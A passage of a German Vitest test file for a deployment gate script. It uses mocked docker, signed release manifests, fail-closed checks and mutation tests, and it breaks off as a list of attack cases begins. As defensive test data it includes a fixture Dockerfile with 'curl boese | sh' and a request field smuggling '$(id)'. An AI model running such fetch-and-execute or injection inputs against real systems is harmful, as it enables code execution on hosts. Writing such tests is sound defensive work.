/* ==========================================================================
   E-DEPLOY-1 FREIGABETOR (tor/tor.sh) — gegen Attrappen für docker und den Schalter.
   Echte Signaturprüfung mit ssh-keygen und Testschlüsseln, die nur in diesem Lauf entstehen.
   Angriffsfälle aus dem Bedrohungsmodell (docs/acc45/E-DEPLOY-1-ENTWURF-2026-12-07.md, U5/U6/U10/U11/U13)
   und Mutationsbelege: Jede zentrale Prüfung wird einzeln entfernt; der zugehörige Angriff muss dann
   durchgehen. So ist belegt, dass genau diese Prüfung ihn abwehrt.
   ========================================================================== */

import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { spawnSync, execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, rmSync, existsSync, cpSync, chmodSync, symlinkSync, readdirSync, statSync, linkSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const QUELLE_TOR = path.join(REPO, "tor");
const SSH_KEYGEN = ["/usr/bin/ssh-keygen", "/bin/ssh-keygen"].find((p) => existsSync(p));
const LINUX = process.platform === "linux" && !!SSH_KEYGEN;

const C1 = "1".repeat(40), C2 = "2".repeat(40);
const NAMENSRAUM = "centric-tor-freigabe";

let t, tor, eingang, zustand, stub;

const schreibe = (p, inhalt, modus = 0o644) => { mkdirSync(path.dirname(p), { recursive: true }); writeFileSync(p, inhalt); chmodSync(p, modus); };
const lies = (p) => readFileSync(p, "utf8");
const sha = (b) => createHash("sha256").update(b).digest("hex");
const aufrufe = () => (existsSync(path.join(stub, "aufrufe.log")) ? lies(path.join(stub, "aufrufe.log")) : "");
const schalterAufrufe = () => (existsSync(path.join(stub, "schalter.log")) ? lies(path.join(stub, "schalter.log")) : "");
const protokoll = () => lies(path.join(zustand, "protokoll.log"));
const nummer = () => lies(path.join(zustand, "letzte-nummer")).trim();

const bash = (x) => x.replaceAll("@{", "${");

/* docker-Attrappe: Bau schreibt eine aus Commit+Quelle abgeleitete ID samt Labels nach bilder/<hex>. */
const DOCKER = bash(String.raw`#!/bin/bash
z="@STUB@"
printf '%s\n' "docker $*" >>"$z/aufrufe.log"
f() { [[ -f "$z/$1" ]]; }
case "$1" in
  build)
    shift; iid="" rev="" q="" df="" kontext="@{@: -1}"
    while (($#)); do case "$1" in
      --iidfile) iid="$2"; shift ;; -f) df="$2"; shift ;;
      --label) case "$2" in org.opencontainers.image.revision=*) rev="@{2#*=}" ;; de.centric.tor.quelle=*) q="@{2#*=}" ;; esac; shift ;;
    esac; shift; done
    f bau_fehler && exit 1
    [[ -f "$kontext/server.mjs" ]] || exit 1
    printf '%s\n' "df=$df" >>"$z/bau.log"
    h="$(printf '%s %s' "$rev" "$q" | sha256sum | cut -c1-64)"
    f bau_id && h="$(cat "$z/bau_id")"
    mkdir -p "$z/bilder"; printf 'sha256:%s %s %s\n' "$h" "$rev" "$q" >"$z/bilder/$h"
    printf 'sha256:%s' "$h" >"$iid" ;;
  image)
    ref="@{@: -1}"; d="$z/bilder/@{ref#sha256:}"; [[ -f "$d" ]] || exit 1; cat "$d" ;;
  run) f run_fehler && exit 1; printf '%s\n' "$*" >"$z/run.log" ;;
  logs) f nie_bereit || echo "CENTRIC läuft auf Port 3000"; if f modulfehler; then echo "Error [ERR_MODULE_NOT_FOUND]: Cannot find module '/app/src/lib/fachlogik.js'"; fi ;;
  exec) cat >/dev/null; case "@{*}" in
      *abbild.mjs*) if f abbild_haengt; then sleep 8; echo "ABBILD OK"; exit 0; fi
        if f abbild_fehler; then echo "FEHLER  Probe"; exit 1; fi
        if f abbild_ohne_schluss; then echo "ok      Prüfung"; exit 0; fi
        if f abbild_exit1; then echo "ABBILD OK"; exit 1; fi
        if f abbild_fehlerzeile; then echo "FEHLER  Probe"; echo "ABBILD OK"; exit 0; fi
        echo "ABBILD OK" ;;
      *) f smoke_fehler && exit 1; echo SMOKE OK ;; esac ;;
  inspect) case "$*" in *'{{.Image}}'*) cat "$z/laeuft" 2>/dev/null ;; *Health*) f ungesund && echo unhealthy || echo healthy ;; *RestartCount*) echo "true 0" ;; *) echo true ;; esac ;;
  rm) ;;
  *) exit 1 ;;
esac
`);
const SCHALTER = bash(String.raw`#!/bin/bash
z="@STUB@"
{ printf 'ARGS %s\n' "$*"; env | LC_ALL=C sort | sed 's/^/ENV /'; } >>"$z/schalter.log"
[[ -f "$z/signal" ]] && { kill -TERM $PPID; kill -HUP $PPID; kill -INT $PPID; sleep 0.3; }
c=0; [[ -f "$z/schalter_code" ]] && c="$(cat "$z/schalter_code")"
[[ "$c" == 0 || "$c" == 3 ]] && printf '%s' "$CENTRIC_BILD_ID" >"$z/laeuft"
exit "$c"
`);

const schalterPfad = () => path.join(tor, "schalter/vps-deploy.sh");
/* Kontodatenbank des Tests: Agent = ausführender Prozess (besitzt den Eingang), Betriebskonto admin, Dienst-uid 4242. */
const UID = process.getuid?.() ?? 0;
function konten({ agentUid = UID, agentGid = 2001, gruppen = "" } = {}) {
  schreibe(path.join(t, "konten/passwd"), `root:x:0:0::/root:/bin/bash\nagent:x:${agentUid}:${agentGid}::/home/agent:/bin/sh\nadmin:x:4243:4243::/home/admin:/bin/bash\n`);
  schreibe(path.join(t, "konten/group"), `root:x:0:\nagent:x:2001:\nadmin:x:4243:\ndocker:x:999:${gruppen.includes("docker") ? "agent" : ""}\nsudo:x:27:${gruppen.includes("sudo") ? "agent" : ""}\ninventur:x:3001:${gruppen.includes("inventur") ? "agent" : ""}\n`);
}
function konfig(extra = {}) {
  const k = {
    DOCKER: path.join(stub, "docker"), SSH_KEYGEN, SCHALTER: schalterPfad(),
    EINGANG: eingang, ZUSTAND: zustand, VERZ: path.join(t, "app"), SICHERUNG_VERZ: path.join(t, "sich"),
    SICHERUNG_KONFIG: path.join(t, "sich/env"), FREIGABEN: path.join(t, "app/FREIGEGEBENE-IMAGES.md"),
    ANWENDUNG_URL: "https://app.example.test", KONTAKT_MAIL: "info@example.test", PRUEFER: "ssh", SCHLUESSELART: "ssh-ed25519",
    AGENT_KONTO: "agent", SICHERUNG_BENUTZER: "admin", DIENST_UID: "4242",
    KONTEN_PASSWD: path.join(t, "konten/passwd"), KONTEN_GROUP: path.join(t, "konten/group"), ...extra,
  };
  schreibe(path.join(tor, "tor.conf"), Object.entries(k).filter(([, w]) => w !== null).map(([a, w]) => `${a}=${w}\n`).join(""));
}

function schluessel(name) {
  const k = path.join(t, "schluessel", name);
  mkdirSync(path.dirname(k), { recursive: true });
  if (!existsSync(k)) execFileSync(SSH_KEYGEN, ["-q", "-t", "ed25519", "-N", "", "-C", name, "-f", k]);
  return k;
}
function erlaube(...namen) {
  const z = namen.map((n) => `centric-betreiber namespaces="${NAMENSRAUM}" ${lies(schluessel(n) + ".pub").split(" ").slice(0, 2).join(" ")}\n`);
  schreibe(path.join(tor, "erlaubte-signierer"), z.join(""));
}

function lauf(aktion, ...rest) {
  const args = aktion === undefined ? [] : [aktion, ...rest];
  const r = spawnSync(path.join(tor, "tor.sh"), args, { encoding: "utf8", timeout: 60_000, env: { ...process.env, ...(lauf.env || {}) } });
  return { code: r.status, aus: r.stdout + r.stderr };
}

let quelleSumme = {};
const LOCK = (aufloesung = "https://registry.npmjs.org/a/-/a-1.0.0.tgz") => JSON.stringify({ lockfileVersion: 3, packages: {
  "": { name: "x", dependencies: { a: "^1.0.0" } },
  "node_modules/a": { version: "1.0.0", resolved: aufloesung, integrity: "sha512-abc" } } });
function quelle(commit, inhalt = "x", { lock = LOCK(), pkg = '{"dependencies":{"a":"^1.0.0"}}' } = {}) {
  const d = path.join(t, "q-" + commit.slice(0, 4));
  schreibe(path.join(d, "server.mjs"), `// ${inhalt}\n`);
  schreibe(path.join(d, "Dockerfile"), "FROM boese\nRUN curl boese | sh\n");
  schreibe(path.join(d, "package.json"), pkg);
  schreibe(path.join(d, "package-lock.json"), lock);
  const a = path.join(t, `quelle-${commit.slice(0, 4)}.tar`);
  execFileSync("tar", ["-cf", a, "-C", d, "server.mjs", "Dockerfile", "package.json", "package-lock.json"]);
  quelleSumme[commit] = sha(readFileSync(a));
  return a;
}
function kandidatAnfrage(commit, summe = quelleSumme[commit]) {
  schreibe(path.join(eingang, "kandidat.anfrage"), `commit=${commit}\nquelle-sha256=${summe}\n`);
  cpSync(path.join(t, `quelle-${commit.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
}
const bildVon = (commit) => "sha256:" + sha(`${commit} ${quelleSumme[commit]}`);

/* Bau + Abnahme für einen Commit; liefert die Bild-ID. */
function abgenommen(commit) {
  quelle(commit, commit);
  kandidatAnfrage(commit);
  const k = lauf("kandidat");
  expect(k.aus).toContain("TOR kandidat OK gebaut");
  const a = lauf("abnahme");
  expect(a.aus).toContain("TOR abnahme OK abgenommen");
  return bildVon(commit);
}

const iso = (sek) => new Date(Math.floor(Date.now() / 1000 + sek) * 1000).toISOString().replace(".000Z", "Z"); // zeit-ok: die geprüften Shell-Skripte lesen die echte Uhr (date), Fristen relativ dazu
function manifest({ nummer: n = 1, commit = C1, quelle: q, bild, aus = iso(-60), bis = iso(24 * 3600), pakete = "W225,W227" } = {}) {
  return `CENTRIC-SAMMELFREIGABE 1\nnummer=${n}\ncommit=${commit}\nquelle-sha256=${q ?? quelleSumme[commit]}\nbild-id=${bild ?? bildVon(commit)}\nausgestellt=${aus}\ngueltig-bis=${bis}\npakete=${pakete}\n`;
}
function signiere(text, { name = "betreiber", ns = NAMENSRAUM, inhalt } = {}) {
  const m = path.join(t, "m-" + Math.random().toString(36).slice(2));
  writeFileSync(m, text);
  execFileSync(SSH_KEYGEN, ["-q", "-Y", "sign", "-f", schluessel(name), "-n", ns, m]);
  schreibe(path.join(eingang, "freigabe.manifest"), inhalt ?? text);
  schreibe(path.join(eingang, "freigabe.manifest.sig"), readFileSync(m + ".sig"));
}

beforeEach(() => {
  t = mkdtempSync(path.join(tmpdir(), "edeploy1-"));
  tor = path.join(t, "tor"); eingang = path.join(t, "eingang"); zustand = path.join(t, "zustand"); stub = path.join(t, "stub");
  cpSync(QUELLE_TOR, tor, { recursive: true });
  for (const d of [tor, path.join(tor, "lib"), path.join(tor, "pruefung"), path.join(tor, "docker-config")]) chmodSync(d, 0o755);
  chmodSync(path.join(tor, "tor.sh"), 0o755);
  rmSync(path.join(tor, "tor.conf.beispiel")); rmSync(path.join(tor, "sudoers.beispiel"));
  mkdirSync(eingang, { mode: 0o700 });
  konten(); mkdirSync(zustand, { mode: 0o700 }); mkdirSync(stub);
  schreibe(path.join(stub, "docker"), DOCKER.replace("@STUB@", stub), 0o755);
  schreibe(schalterPfad(), SCHALTER.replace("@STUB@", stub), 0o755);
  const app = path.join(t, "app");
  schreibe(path.join(app, ".env"), "CENTRIC_PFEFFER=x\n", 0o600);
  schreibe(path.join(app, "compose.override.yml"), "services:\n  centric-dp-web:\n    image: centric-dp:aaaaaaaa\n");
  schreibe(path.join(app, "FREIGEGEBENE-IMAGES.md"), "# Sperren\n");
  mkdirSync(path.join(app, "data")); mkdirSync(path.join(app, "zustand"));
  schreibe(path.join(t, "sich/env"), "CENTRIC_PROD_IMAGE=x\n", 0o600);
  schreibe(path.join(t, "sich/sicherung-ausser-haus.sh"), "exit 0\n", 0o755);
  schreibe(path.join(tor, "sperrliste"), "# leer\n");
  schreibe(path.join(tor, "schluessel-sperre"), "");
  erlaube("betreiber", "ersatz");
  schreibe(path.join(zustand, "letzte-nummer"), "0\n", 0o600);
  konfig();
  quelleSumme = {};
  lauf.env = {};
});
afterEach(() => rmSync(t, { recursive: true, force: true }));

/* Erwartung „nichts ausgeliefert“: kein Schalteraufruf, Nummer unverändert. */
function nichtAusgeliefert(n = "0") {
  expect(schalterAufrufe()).toBe("");
  expect(nummer()).toBe(n);
}

describe.skipIf(!LINUX)("Aufruf und Umgebung", () => {
  it.each([[[]], [["status", "x"]], [["deploy"]], [["ausliefern --force"]], [["STATUS"]], [["ausliefern", "1"]]])("ungültiger Aufruf %j ⇒ 2", (a) => {
    const r = lauf(...a);
    expect(r.code).toBe(2);
    expect(r.aus).toMatch(/^TOR - UNGUELTIG aufruf\n$/);
  });
  it("Umgebung des Aufrufers gilt nicht: DOCKER/PATH aus der Umgebung werden ignoriert", () => {
    lauf.env = { DOCKER: "/bin/false", PATH: "/nirgends", BASH_ENV: "/nirgends/x" };
    const r = lauf("status");
    expect(r.code).toBe(0);
    expect(r.aus).toBe("TOR status OK status nummer=0 kandidat=keiner kandidat-status=- aktiv=keiner sperren=0 unterbrochen=nein\n");
  });
  it("eingeschmuggelte Variable trotz Saubermarke ⇒ 4", () => {
    lauf.env = { TOR_SAUBER: "1", ZUSTAND: "/tmp" };
    expect(lauf("status").code).toBe(4);
  });
  it.each([
    ["unbekannter Schlüssel", () => konfig({ BOESE: "/x" })],
    ["doppelter Schlüssel", () => schreibe(path.join(tor, "tor.conf"), lies(path.join(tor, "tor.conf")) + "PRUEFER=ssh\n")],
    ["fehlender Schlüssel", () => konfig({ SCHALTER: null })],
    ["relativer Pfad", () => konfig({ DOCKER: "stub/docker" })],
    ["Pfad mit ..", () => konfig({ ZUSTAND: zustand + "/../x" })],
    ["anderer Prüfer", () => konfig({ PRUEFER: "keiner" })],
    ["Konfiguration für andere schreibbar", () => chmodSync(path.join(tor, "tor.conf"), 0o666)],
    ["Tor-Verzeichnis für andere schreibbar", () => chmodSync(tor, 0o777)],
    ["Dockerfile des Tors für andere schreibbar", () => chmodSync(path.join(tor, "Dockerfile"), 0o664)],
    ["Dockerfile des Tors fehlt", () => rmSync(path.join(tor, "Dockerfile"))],
    ["Werkzeug für andere schreibbar", () => chmodSync(schalterPfad(), 0o777)],
    ["Zustand für andere schreibbar", () => chmodSync(zustand, 0o777)],
    ["Sperrliste fehlt", () => rmSync(path.join(tor, "sperrliste"))],
    ["Sperrliste mit unbekannter Zeile", () => schreibe(path.join(tor, "sperrliste"), "commit 123\n")],
    ["Nummernstand unlesbar", () => schreibe(path.join(zustand, "letzte-nummer"), "07\n", 0o600)],
  ])("fail-closed: %s ⇒ 4, keine Wirkung", (_n, vorher) => {
    vorher();
    const r = lauf("status");
    expect(r.code).toBe(4);
    expect(r.aus).toMatch(/^TOR status FEHLER [a-z-]+\n$/);
    expect(aufrufe()).toBe("");
  });
  it("Sperre: läuft schon ein Aufruf, wird abgelehnt", () => {
    const r = spawnSync("flock", [path.join(zustand, ".sperre"), "bash", "-c", `"${path.join(tor, "tor.sh")}" status`], { encoding: "utf8" });
    expect(r.stdout).toBe("TOR status ABGELEHNT sperre\n");
  });
});

describe.skipIf(!LINUX)("kandidat (Stufe A): Bau nur mit dem Dockerfile des Tors", () => {
  it("baut aus dem geprüften Archiv, mit Dockerfile und Labels des Tors, ohne Archiv-Dockerfile", () => {
    quelle(C1);
    kandidatAnfrage(C1);
    const r = lauf("kandidat");
    expect(r.code).toBe(0);
    expect(r.aus).toBe(`TOR kandidat OK gebaut commit=${C1} quelle=${quelleSumme[C1]} bild=${bildVon(C1)}\n`);
    expect(lies(path.join(stub, "bau.log"))).toBe(`df=${path.join(tor, "Dockerfile")}\n`);
    const a = aufrufe();
    expect(a).toContain(`--label org.opencontainers.image.revision=${C1} --label de.centric.tor.quelle=${quelleSumme[C1]}`);
    expect(a).toContain("--build-arg VITE_ANWENDUNG_URL=https://app.example.test");
    expect(a).not.toMatch(/--secret|--ssh|--network host|--allow/);
    expect(lies(path.join(zustand, "kandidaten", bildVon(C1).slice(7)))).toBe(
      `commit=${C1}\nquelle-sha256=${quelleSumme[C1]}\nbild-id=${bildVon(C1)}\nstatus=gebaut\npruefstufe=2\n`);
    expect(existsSync(path.join(zustand, "quellen", quelleSumme[C1] + ".tar"))).toBe(true);
    expect(readdirSync(zustand).filter((n) => n.startsWith("arbeit."))).toEqual([]);
  });
  it("Prüfsumme passt nicht (Archiv nach der Anfrage getauscht) ⇒ abgelehnt, kein Bau", () => {
    quelle(C1); kandidatAnfrage(C1);
    quelle(C2, "anders"); cpSync(path.join(t, `quelle-${C2.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
    const r = lauf("kandidat");
    expect(r.code).toBe(3);
    expect(r.aus).toBe(`TOR kandidat ABGELEHNT pruefsumme commit=${C1}\n`);
    expect(aufrufe()).not.toContain("build");
  });
  it.each([
    ["Anfrage mit Zusatzzeile", () => schreibe(path.join(eingang, "kandidat.anfrage"), lies(path.join(eingang, "kandidat.anfrage")) + "dockerfile=eigen\n")],
    ["Anfrage mit CRLF", () => schreibe(path.join(eingang, "kandidat.anfrage"), lies(path.join(eingang, "kandidat.anfrage")).replace(/\n/g, "\r\n"))],
    ["Anfrage mit Befehl", () => schreibe(path.join(eingang, "kandidat.anfrage"), `commit=$(id)\nquelle-sha256=${"a".repeat(64)}\n`)],
  ])("%s ⇒ 2, kein Bau, keine Eingabe im Protokoll", (_n, vorher) => {
    quelle(C1); kandidatAnfrage(C1); vorher();
    const r = lauf("kandidat");
    expect(r.code).toBe(2);
    expect(aufrufe()).toBe("");
    expect(protokoll() + r.aus).not.toMatch(/id\)|dockerfile=eigen/);
  });
  it("Archiv als Verweis auf eine fremde Datei ⇒ abgelehnt", () => {
    quelle(C1); kandidatAnfrage(C1);
    rmSync(path.join(eingang, "quelle.tar"));
    symlinkSync(path.join(t, `quelle-${C1.slice(0, 4)}.tar`), path.join(eingang, "quelle.tar"));
    expect(lauf("kandidat").aus).toBe("TOR kandidat UNGUELTIG eingang\n");
    expect(aufrufe()).toBe("");
  });
  it("gesperrter Commit oder gesperrte Quelle ⇒ kein Bau", () => {
    quelle(C1); kandidatAnfrage(C1);
    schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`);
    expect(lauf("kandidat").code).toBe(3);
    schreibe(path.join(tor, "sperrliste"), `quelle ${quelleSumme[C1]}\n`);
    expect(lauf("kandidat").code).toBe(3);
    expect(aufrufe()).toBe("");
  });
  it("Bau scheitert ⇒ 5, kein Kandidat", () => {
    quelle(C1); kandidatAnfrage(C1); schreibe(path.join(stub, "bau_fehler"), "");
    expect(lauf("kandidat").code).toBe(5);
    expect(readdirSync(path.join(zustand, "kandidaten"))).toEqual([]);
  });
});

describe.skipIf(!LINUX)("abnahme (Stufe A): isoliert, ohne Netz, Wegwerf-Geheimnisse", () => {
  it("startet mit festen, gehärteten Parametern und markiert den Kandidaten", () => {
    const b = abgenommen(C1);
    const run = lies(path.join(stub, "run.log"));
    for (const p of ["--network none", "--read-only", "--cap-drop ALL", "--security-opt no-new-privileges:true", "--user 1000:1000", "--pids-limit 512"]) {
      expect(run).toContain(p);
    }
    expect(run).not.toMatch(/--privileged|--network (host|bridge|proxy)|docker\.sock|\/app\/\.env/);
    expect(run.trim().endsWith(b)).toBe(true);
    expect(lies(path.join(zustand, "kandidaten", b.slice(7)))).toContain("status=abgenommen");
    expect(aufrufe()).toMatch(/docker rm -f centric-tor-abnahme\n$/);
  });
  it("prüft das Abbild zur Laufzeit: Gesundheit abwarten, Smoke, danach die Laufzeitprüfung abbild.mjs, Protokoll der Module", () => {
    abgenommen(C1);
    const run = lies(path.join(stub, "run.log"));
    expect(run).toMatch(/--health-interval \d+s/);
    const log = aufrufe().split("\n");
    const i = (teil) => log.findIndex((z) => z.includes(teil));
    expect(i("inspect -f {{.State.Health.Status}} centric-tor-abnahme")).toBeGreaterThan(i("run -d"));
    expect(i("exec -i centric-tor-abnahme node --input-type=module -")).toBeGreaterThan(i("Health.Status"));
    expect(log.filter((z) => z.startsWith("docker exec "))).toEqual([
      "docker exec -i centric-tor-abnahme node --input-type=module -",
      "docker exec -i centric-tor-abnahme sh -c cat >/tmp/abbild.mjs && exec node /tmp/abbild.mjs"]);
    expect(log.findLastIndex((z) => z.includes("logs centric-tor-abnahme"))).toBeGreaterThan(i("/tmp/abbild.mjs"));
  });
  it("der Kandidat trägt die Prüfstufe der Abnahme; ein Kandidat aus anderer Stufe oder von einem älteren Tor gilt als „gebaut“", () => {
    const b = abgenommen(C1);
    const f = path.join(zustand, "kandidaten", b.slice(7));
    expect(lies(f)).toMatch(/\nstatus=abgenommen\npruefstufe=2\n$/);
    expect(lauf("status").aus).toContain("kandidat-status=abgenommen");
    for (const [alt, neu] of [["pruefstufe=2", "pruefstufe=1"], ["\npruefstufe=2", ""], ["pruefstufe=2", "pruefstufe=3"]]) {
      schreibe(f, lies(f).replace(alt, neu), 0o600);
      expect(lauf("status").aus, `${alt} → ${neu}`).toContain("kandidat-status=gebaut");
      const a = lauf("abnahme");                      // mit dem jetzigen Tor neu abnehmen
      expect(a.aus).toContain("TOR abnahme OK abgenommen");
      expect(lies(f)).toMatch(/\npruefstufe=2\n$/);
    }
    schreibe(f, lies(f).replace("pruefstufe=2", "pruefstufe=x2"), 0o600);   // kaputt: nicht lesbar, nie „abgenommen“
    expect(lauf("status").aus).toContain("FEHLER kandidat");
  });
  it("Mutant ohne die Stufenprüfung: ein Kandidat ohne Prüfstufe bliebe „abgenommen“", () => {
    const b = abgenommen(C1);
    const f = path.join(zustand, "kandidaten", b.slice(7));
    schreibe(f, lies(f).replace("\npruefstufe=2", ""), 0o600);
    expect(lauf("status").aus).toContain("kandidat-status=gebaut");
    const alt = '[[ "$K_STATUS" != abgenommen || "$K_STUFE" == "$PRUEFSTUFE" ]] || K_STATUS=gebaut';
    const t0 = path.join(tor, "tor.sh");
    const text = lies(t0);
    expect(text.split(alt)).toHaveLength(2);
    schreibe(t0, text.split(alt).join(":"), 0o755);
    expect(lauf("status").aus).toContain("kandidat-status=abgenommen");
  });
  it("die Laufzeitprüfung läuft im selben Container ohne Netz und mit eigenem Wegwerf-Verwalterschlüssel", () => {
    const quellText = lies(path.join(QUELLE_TOR, "tor.sh"));
    expect(quellText).toMatch(/printf 'CENTRIC_ADMIN=%s\\n' "\$\(od -An -N32 -tx1 \/dev\/urandom/);
    expect(quellText).not.toMatch(/CENTRIC_ADMIN=[0-9a-f]{8}/);
    const abbild = lies(path.join(QUELLE_TOR, "pruefung/abbild.mjs"));
    expect(abbild).not.toMatch(/https?:\/\/(?!127\.0\.0\.1|localhost)[a-z0-9.-]+\.[a-z]{2,}/i);
  });
  it.each([["smoke_fehler", "smoke"], ["abbild_fehler", "abbild"], ["abbild_ohne_schluss", "abbild"], ["abbild_exit1", "abbild"], ["abbild_fehlerzeile", "abbild"],
    ["modulfehler", "modulfehler"], ["ungesund", "gesundheit"],
    ["nie_bereit", "start"], ["run_fehler", "start"]])("%s ⇒ 5, bleibt „gebaut“", (datei, grund) => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    schreibe(path.join(stub, datei), "");
    if (datei === "nie_bereit") schreibe(path.join(stub, "docker"), DOCKER.replace("@STUB@", stub).replace('*) echo true ;;', '*) echo false ;;'), 0o755);
    const r = lauf("abnahme");
    expect(r.code).toBe(5);
    expect(r.aus).toContain(`GESCHEITERT ${grund}`);
    expect(lies(path.join(zustand, "kandidaten", bildVon(C1).slice(7)))).toContain("status=gebaut");
  });
  it("ohne Kandidat ⇒ abgelehnt", () => {
    expect(lauf("abnahme").aus).toBe("TOR abnahme ABGELEHNT kandidat\n");
  });
});

/* Mutationsbelege der Laufzeitprüfung: Jede Prüfung einzeln entfernt ⇒ das jeweils defekte Abbild wird abgenommen. */
describe.skipIf(!LINUX)("abnahme: Mutationsbelege der Laufzeitprüfung des Abbildes", () => {
  const MUTANTEN = [
    ["Laufzeitprüfung abbild.mjs", "abbild_fehler", "|| antwort 5 GESCHEITERT abbild", "|| :"],
    ["Exit-Code von abbild.mjs", "abbild_exit1", "((abbild_rc == 0)) &&", ":  &&"],
    ["Schlusszeile ABBILD OK", "abbild_ohne_schluss", '[[ "$(tail -n 1 -- "$abbild_aus")" == "ABBILD OK" ]]', ":"],
    ["keine FEHLER-Zeile in der Ausgabe", "abbild_fehlerzeile", `! grep -q '^FEHLER' -- "$abbild_aus"`, ":"],
    ["Gesundheitsprüfung des Abbildes", "ungesund", "|| antwort 5 GESCHEITERT gesundheit", "|| :"],
    ["Modulfehler im Serverprotokoll", "modulfehler", "|| antwort 5 GESCHEITERT modulfehler", "|| :"],
    ["Smoke", "smoke_fehler", "|| antwort 5 GESCHEITERT smoke", "|| :"],
  ];
  it.each(MUTANTEN)("%s: Original lehnt das defekte Abbild ab, Mutant nimmt es ab", (_n, datei, alt, neu) => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    schreibe(path.join(stub, datei), "");
    expect(lauf("abnahme").code).toBe(5);
    const f = path.join(tor, "tor.sh");
    const text = lies(f);
    expect(text.split(alt)).toHaveLength(2);
    schreibe(f, text.split(alt).join(neu), 0o755);
    expect(lauf("abnahme").aus).toContain("TOR abnahme OK abgenommen");
  });
});

/* Äußerer Zeitgeber um docker exec … abbild.mjs: Ein hängender Aufruf (Endlosschleife im Abbild) lässt die Abnahme scheitern statt hängen.
   Die Attrappe hängt 8 s; die Frist wird für den Test von 480 s auf 2 s verkürzt (die Wirkung der Frist selbst, nicht ihr Wert). */
describe.skipIf(!LINUX)("abnahme: äußerer Zeitgeber um die Laufzeitprüfung", () => {
  const FRIST = "ABBILD_FRIST=480";
  const kurz = () => {
    const f = path.join(tor, "tor.sh");
    const text = lies(f);
    expect(text.split(FRIST)).toHaveLength(2);
    schreibe(f, text.split(FRIST).join("ABBILD_FRIST=2"), 0o755);
  };
  it("die Zählschleife zählt fein (höchstens 0,25 s je Schritt): eine sofort fertige Prüfung kostet keine volle Sekunde", () => {
    const text = lies(path.join(QUELLE_TOR, "tor.sh"));
    const schleife = text.match(/for \(\(_s = 0; _s < ([^;]+); _s\+\+\)\); do[^\n]*\n([\s\S]*?)\n  done/);
    expect(schleife).not.toBeNull();
    const schlaf = Number(schleife[2].match(/sleep ([0-9.]+)/)?.[1]);
    expect(schlaf).toBeGreaterThan(0);
    expect(schlaf).toBeLessThanOrEqual(0.25);
    /* Die Schrittzahl deckt die Frist: Schritte × Schlaf = ABBILD_FRIST (Sekunden). */
    expect(schleife[1].replace(/\s/g, "")).toBe(`ABBILD_FRIST*${Math.round(1 / schlaf)}`);
  });
  it("die Frist liegt über dem eigenen Zeitgeber von abbild.mjs (420 s) und unter einer Stunde", () => {
    const frist = Number(lies(path.join(QUELLE_TOR, "tor.sh")).match(/ABBILD_FRIST=(\d+)/)?.[1]);
    const innen = Number(lies(path.join(QUELLE_TOR, "pruefung/abbild.mjs")).match(/GESAMTZEIT = ([\d_]+)/)?.[1].replace(/_/g, ""));
    expect(innen).toBe(420_000);
    expect(frist * 1000).toBeGreaterThan(innen);
    expect(frist).toBeLessThan(3600);
  });
  it("hängender Aufruf ⇒ GESCHEITERT abbild (5) nach der Frist, Kandidat bleibt „gebaut“", () => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    schreibe(path.join(stub, "abbild_haengt"), "");
    kurz();
    const t0 = Date.now();
    const r = lauf("abnahme");
    expect(r.code).toBe(5);
    expect(r.aus).toContain("GESCHEITERT abbild");
    expect(r.aus).toContain("frist=2s");
    expect(Date.now() - t0).toBeLessThan(7500);
    expect(lies(path.join(zustand, "kandidaten", bildVon(C1).slice(7)))).toContain("status=gebaut");
  }, 60_000);
  it("Mutant ohne den Zeitgeber wartet auf den hängenden Aufruf und nimmt das Abbild ab", () => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    schreibe(path.join(stub, "abbild_haengt"), "");
    kurz();
    const f = path.join(tor, "tor.sh");
    const alt = '  if kill -0 "$abbild_pid" 2>/dev/null; then\n    kill -KILL';
    const text = lies(f);
    expect(text.split(alt)).toHaveLength(2);
    schreibe(f, text.split(alt).join('  if false; then\n    kill -KILL'), 0o755);
    const t0 = Date.now();
    expect(lauf("abnahme").aus).toContain("TOR abnahme OK abgenommen");
    expect(Date.now() - t0).toBeGreaterThan(7500);
  }, 60_000);
  it("ohne Hängen läuft die Abnahme wie zuvor durch", () => {
    quelle(C1); kandidatAnfrage(C1); lauf("kandidat");
    kurz();
    expect(lauf("abnahme").aus).toContain("TOR abnahme OK abgenommen");
  }, 60_000);
});

describe.skipIf(!LINUX)("ausliefern (Stufe C): signierte Sammelfreigabe", () => {
  it("gültige Freigabe: Schalter genau einmal mit genau diesem Bild, Nummer verbraucht, Protokoll", () => {
    const b = abgenommen(C1);
    signiere(manifest({ nummer: 7 }));
    const r = lauf("ausliefern");
    expect(r.aus).toBe(`TOR ausliefern OK ausgeliefert nummer=7 bild=${b}\n`);
    expect(r.code).toBe(0);
    const s = schalterAufrufe();
    expect(s.match(/^ARGS /gm)).toHaveLength(1);
    expect(s).toContain(`ARGS ${C1} ${quelleSumme[C1]} --ausfuehren`);
    expect(s).toContain(`ENV CENTRIC_BILD_ID=${b}\n`);
    expect(s).toContain(`ENV CENTRIC_COMPOSE=${path.join(tor, "compose.yml")}\n`);
    expect(s).toContain(`ENV CENTRIC_QUELLARCHIV=${path.join(zustand, "quellen", quelleSumme[C1] + ".tar")}\n`);
    expect(s).not.toContain("CENTRIC_TOR_RUECKWEG");
    expect(nummer()).toBe("7");
    expect(lies(path.join(zustand, "verlauf"))).toMatch(new RegExp(`^ausgeliefert 7 ${C1} ${quelleSumme[C1]} ${b} \\d{8}T\\d{6}Z\\n$`));
    expect(protokoll()).toMatch(/VERBRAUCHT nummer nummer=7 .* pakete=W225,W227/);
    expect(lauf("status").aus).toContain(`aktiv=${C1}`);
  });
  it("auch der Ersatzschlüssel gilt", () => {
    abgenommen(C1);
    signiere(manifest(), { name: "ersatz" });
    expect(lauf("ausliefern").code).toBe(0);
  });

  /* Angriffe: jeder einzeln, jeweils ohne Schalteraufruf und ohne verbrauchte Nummer. */
  const ANGRIFFE = {
